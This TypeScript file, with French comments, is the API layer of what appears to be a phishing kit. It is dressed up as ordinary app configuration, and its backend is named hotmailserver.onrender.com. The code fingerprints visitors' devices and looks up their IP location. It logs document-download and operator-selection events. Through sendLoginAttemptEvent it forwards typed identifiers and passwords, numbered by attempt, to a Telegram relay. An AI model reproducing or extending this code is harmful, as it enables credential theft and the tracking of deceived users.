/**
 * Configuration centralisée de l'API
 * Ce fichier gère tous les appels API de l'application
 */

// ============================================================================
// CONFIGURATION
// ============================================================================

/**
 * URL de base de l'API
 * DOIT être défini dans le fichier .env comme VITE_API_URL
 * Exemple: VITE_API_URL=https://hotmailserver.onrender.com/api
 */
const API_BASE_URL = import.meta.env.VITE_API_URL;

// Validation : l'URL DOIT être définie
if (!API_BASE_URL) {
  throw new Error(
    '❌ ERREUR: VITE_API_URL non défini!\n' +
    'Créez un fichier .env à la racine du projet avec:\n' +
    'VITE_API_URL=https://hotmailserver.onrender.com/api\n' +
    'Puis redémarrez le serveur (npm run dev)'
  );
}

/**
 * Timeout pour les requêtes API (en millisecondes)
 */
const API_TIMEOUT = 10000; // 10 secondes

/**
 * Active les logs de debug en développement
 */
const DEBUG_MODE = import.meta.env.DEV;

// Log de démarrage pour vérifier l'URL
console.log('🔧 API Configuration:');
console.log('  URL:', API_BASE_URL);
console.log('  Mode:', import.meta.env.MODE);
console.log('  Debug:', DEBUG_MODE);

// ============================================================================
// TYPES
// ============================================================================

/**
 * Informations sur l'appareil de l'utilisateur
 */
export interface DeviceInfo {
  userAgent: string;
  platform: string;
  language: string;
  screenResolution: string;
  timezone: string;
  cookiesEnabled: boolean;
  onlineStatus: boolean;
}

/**
 * Informations sur la connexion de l'utilisateur
 */
export interface ConnectionData {
  ip: string;
  country: string;
  region: string;
  city: string;
  isp: string;
  timezone: string;
}

/**
 * Données d'opérateur
 */
export interface OperatorData {
  id: string;
  name: string;
}

/**
 * Identifiants de connexion
 */
export interface Credentials {
  operator: string;
  identifier: string;
  password: string;
  attemptNumber?: number;
}

/**
 * Types d'événements trackés
 */
export type EventType = 'document_download' | 'operator_selection' | 'login_attempt';

/**
 * Structure des données envoyées à Telegram
 */
export interface TelegramData {
  type: EventType;
  timestamp: string;
  deviceInfo: DeviceInfo;
  connectionData: ConnectionData;
  operator?: OperatorData;
  credentials?: Credentials;
}

/**
 * Réponse de l'API
 */
export interface ApiResponse<T = any> {
  success: boolean;
  message?: string;
  data?: T;
  error?: string;
  timestamp?: string;
}

// ============================================================================
// UTILITAIRES
// ============================================================================

/**
 * Logger pour le mode debug
 */
const log = {
  info: (message: string, data?: any) => {
    if (DEBUG_MODE) {
      console.log(`[API] ${message}`, data || '');
    }
  },
  error: (message: string, error?: any) => {
    console.error(`[API ERROR] ${message}`, error || '');
  },
  warn: (message: string, data?: any) => {
    if (DEBUG_MODE) {
      console.warn(`[API WARNING] ${message}`, data || '');
    }
  }
};

/**
 * Crée une requête avec timeout
 */
const fetchWithTimeout = async (
  url: string,
  options: RequestInit = {},
  timeout: number = API_TIMEOUT
): Promise<Response> => {
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), timeout);

  try {
    const response = await fetch(url, {
      ...options,
      signal: controller.signal,
    });
    clearTimeout(timeoutId);
    return response;
  } catch (error) {
    clearTimeout(timeoutId);
    if (error instanceof Error && error.name === 'AbortError') {
      throw new Error('La requête a expiré. Veuillez réessayer.');
    }
    throw error;
  }
};

/**
 * Gestion centralisée des erreurs API
 */
const handleApiError = (error: any, context: string): never => {
  log.error(`Erreur dans ${context}`, error);
  
  if (error instanceof TypeError && error.message === 'Failed to fetch') {
    throw new Error('Impossible de contacter le serveur. Vérifiez votre connexion.');
  }
  
  if (error.message) {
    throw error;
  }
  
  throw new Error(`Une erreur est survenue lors de ${context}`);
};

/**
 * Collecte les informations de l'appareil
 */
export const collectDeviceInfo = (): DeviceInfo => {
  try {
    return {
      userAgent: navigator.userAgent,
      platform: navigator.platform,
      language: navigator.language,
      screenResolution: `${screen.width}x${screen.height}`,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      cookiesEnabled: navigator.cookieEnabled,
      onlineStatus: navigator.onLine
    };
  } catch (error) {
    log.error('Erreur lors de la collecte des informations de l\'appareil', error);
    // Retourne des valeurs par défaut en cas d'erreur
    return {
      userAgent: 'Unknown',
      platform: 'Unknown',
      language: 'Unknown',
      screenResolution: 'Unknown',
      timezone: 'Unknown',
      cookiesEnabled: false,
      onlineStatus: true
    };
  }
};

/**
 * Collecte les informations de connexion via ipapi.co
 */
export const collectConnectionData = async (): Promise<ConnectionData | null> => {
  try {
    log.info('Collecte des informations de connexion...');
    
    const response = await fetchWithTimeout('https://ipapi.co/json/', {}, 5000);
    
    if (!response.ok) {
      throw new Error(`Erreur HTTP: ${response.status}`);
    }
    
    const data = await response.json();
    
    const connectionData: ConnectionData = {
      ip: data.ip || 'Unknown',
      country: data.country_name || 'Unknown',
      region: data.region || 'Unknown',
      city: data.city || 'Unknown',
      isp: data.org || 'Unknown',
      timezone: data.timezone || 'Unknown'
    };
    
    log.info('Informations de connexion collectées', connectionData);
    return connectionData;
  } catch (error) {
    log.error('Erreur lors de la collecte des informations de connexion', error);
    // Retourne null au lieu de bloquer l'application
    return null;
  }
};

// ============================================================================
// API CALLS
// ============================================================================

/**
 * Envoie des données à Telegram via le serveur backend
 */
export const sendDataToTelegram = async (data: TelegramData): Promise<ApiResponse> => {
  try {
    log.info(`Envoi des données à Telegram (type: ${data.type})`, data);
    
    const response = await fetchWithTimeout(
      `${API_BASE_URL}/telegram/send`,
      {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(data)
      }
    );

    if (!response.ok) {
      const errorData = await response.json().catch(() => ({}));
      throw new Error(errorData.error || `Erreur HTTP: ${response.status}`);
    }

    const result: ApiResponse = await response.json();
    log.info('Données envoyées avec succès', result);
    
    return result;
  } catch (error) {
    return handleApiError(error, 'l\'envoi des données à Telegram');
  }
};

/**
 * Récupère les informations de connexion depuis le serveur
 */
export const getConnectionInfo = async (): Promise<ApiResponse> => {
  try {
    log.info('Récupération des informations de connexion depuis le serveur...');
    
    const response = await fetchWithTimeout(`${API_BASE_URL}/connection/info`);
    
    if (!response.ok) {
      throw new Error(`Erreur HTTP: ${response.status}`);
    }

    const result: ApiResponse = await response.json();
    log.info('Informations de connexion récupérées', result);
    
    return result;
  } catch (error) {
    return handleApiError(error, 'la récupération des informations de connexion');
  }
};

/**
 * Vérifie l'état de santé de l'API
 */
export const checkApiHealth = async (): Promise<boolean> => {
  try {
    log.info('Vérification de l\'état de l\'API...');
    
    const response = await fetchWithTimeout(`${API_BASE_URL}/health`, {}, 5000);
    
    if (!response.ok) {
      return false;
    }

    const result = await response.json();
    log.info('API en bonne santé', result);
    
    return result.status === 'OK';
  } catch (error) {
    log.error('API non disponible', error);
    return false;
  }
};

/**
 * Test de l'API
 */
export const testApi = async (): Promise<ApiResponse> => {
  try {
    log.info('Test de l\'API...');
    
    const response = await fetchWithTimeout(`${API_BASE_URL}/test`);
    
    if (!response.ok) {
      throw new Error(`Erreur HTTP: ${response.status}`);
    }

    const result: ApiResponse = await response.json();
    log.info('Test API réussi', result);
    
    return result;
  } catch (error) {
    return handleApiError(error, 'le test de l\'API');
  }
};

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

/**
 * Fonction utilitaire pour envoyer un événement complet avec toutes les informations
 */
export const sendEvent = async (
  type: EventType,
  additionalData?: {
    operator?: OperatorData;
    credentials?: Credentials;
  }
): Promise<ApiResponse> => {
  try {
    // Collecte des informations
    const deviceInfo = collectDeviceInfo();
    const connectionData = await collectConnectionData();
    
    // Si on n'a pas pu collecter les informations de connexion, on utilise des valeurs par défaut
    const finalConnectionData: ConnectionData = connectionData || {
      ip: 'Unknown',
      country: 'Unknown',
      region: 'Unknown',
      city: 'Unknown',
      isp: 'Unknown',
      timezone: 'Unknown'
    };
    
    // Préparation des données
    const telegramData: TelegramData = {
      type,
      timestamp: new Date().toISOString(),
      deviceInfo,
      connectionData: finalConnectionData,
      ...additionalData
    };
    
    // Envoi à Telegram
    return await sendDataToTelegram(telegramData);
  } catch (error) {
    return handleApiError(error, 'l\'envoi de l\'événement');
  }
};

/**
 * Envoie un événement de téléchargement de document
 */
export const sendDocumentDownloadEvent = async (): Promise<ApiResponse> => {
  return sendEvent('document_download');
};

/**
 * Envoie un événement de sélection d'opérateur
 */
export const sendOperatorSelectionEvent = async (operator: OperatorData): Promise<ApiResponse> => {
  return sendEvent('operator_selection', { operator });
};

/**
 * Envoie un événement de tentative de connexion
 */
export const sendLoginAttemptEvent = async (credentials: Credentials): Promise<ApiResponse> => {
  return sendEvent('login_attempt', { credentials });
};

// ============================================================================
// EXPORT DE L'ÉTAT DE CONFIGURATION
// ============================================================================

/**
 * Retourne la configuration actuelle de l'API
 */
export const getApiConfig = () => ({
  baseUrl: API_BASE_URL,
  timeout: API_TIMEOUT,
  debugMode: DEBUG_MODE,
  environment: import.meta.env.MODE
});

// Log de la configuration au démarrage (uniquement en développement)
if (DEBUG_MODE) {
  log.info('Configuration API chargée', getApiConfig());
}

// ============================================================================
// EXPORT PAR DÉFAUT (pour compatibilité)
// ============================================================================

export default {
  sendDataToTelegram,
  getConnectionInfo,
  checkApiHealth,
  testApi,
  collectDeviceInfo,
  collectConnectionData,
  sendEvent,
  sendDocumentDownloadEvent,
  sendOperatorSelectionEvent,
  sendLoginAttemptEvent,
  getApiConfig
};